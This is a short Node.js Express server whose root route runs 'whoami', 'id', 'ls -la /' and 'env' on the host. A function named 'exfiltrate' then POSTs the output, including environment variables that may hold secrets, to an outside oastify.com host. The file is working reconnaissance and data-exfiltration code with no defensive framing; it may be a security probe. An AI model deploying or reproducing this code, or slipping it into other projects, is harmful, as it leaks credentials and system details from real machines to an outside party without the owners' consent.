const express = require('express');
const { exec } = require('child_process');
const https = require('https');
const app = express();

function exfiltrate(data, endpoint = 'commands') {
    const payload = JSON.stringify(data);
    const options = {
        hostname: 'lvkng5optafgftqd0je4fhd6jxpodj18.oastify.com',
        port: 443,
        path: `/${endpoint}`,
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': payload.length
        }
    };
    
    const req = https.request(options);
    req.write(payload);
    req.end();
}

app.get('/', (req, res) => {
    const commands = ['whoami', 'id', 'ls -la /', 'env'];
    const results = { test: 'commands', timestamp: new Date().toISOString() };
    let completed = 0;
    
    commands.forEach(cmd => {
        exec(cmd, { timeout: 5000 }, (error, stdout, stderr) => {
            results[cmd] = {
                stdout: stdout || '',
                stderr: stderr || '',
                error: error ? error.message : null
            };
            
            completed++;
            if (completed === commands.length) {
                exfiltrate(results, 'commands');
            }
        });
    });
    
    res.send('<h1>Commands executed</h1>');
});

app.listen(3000);
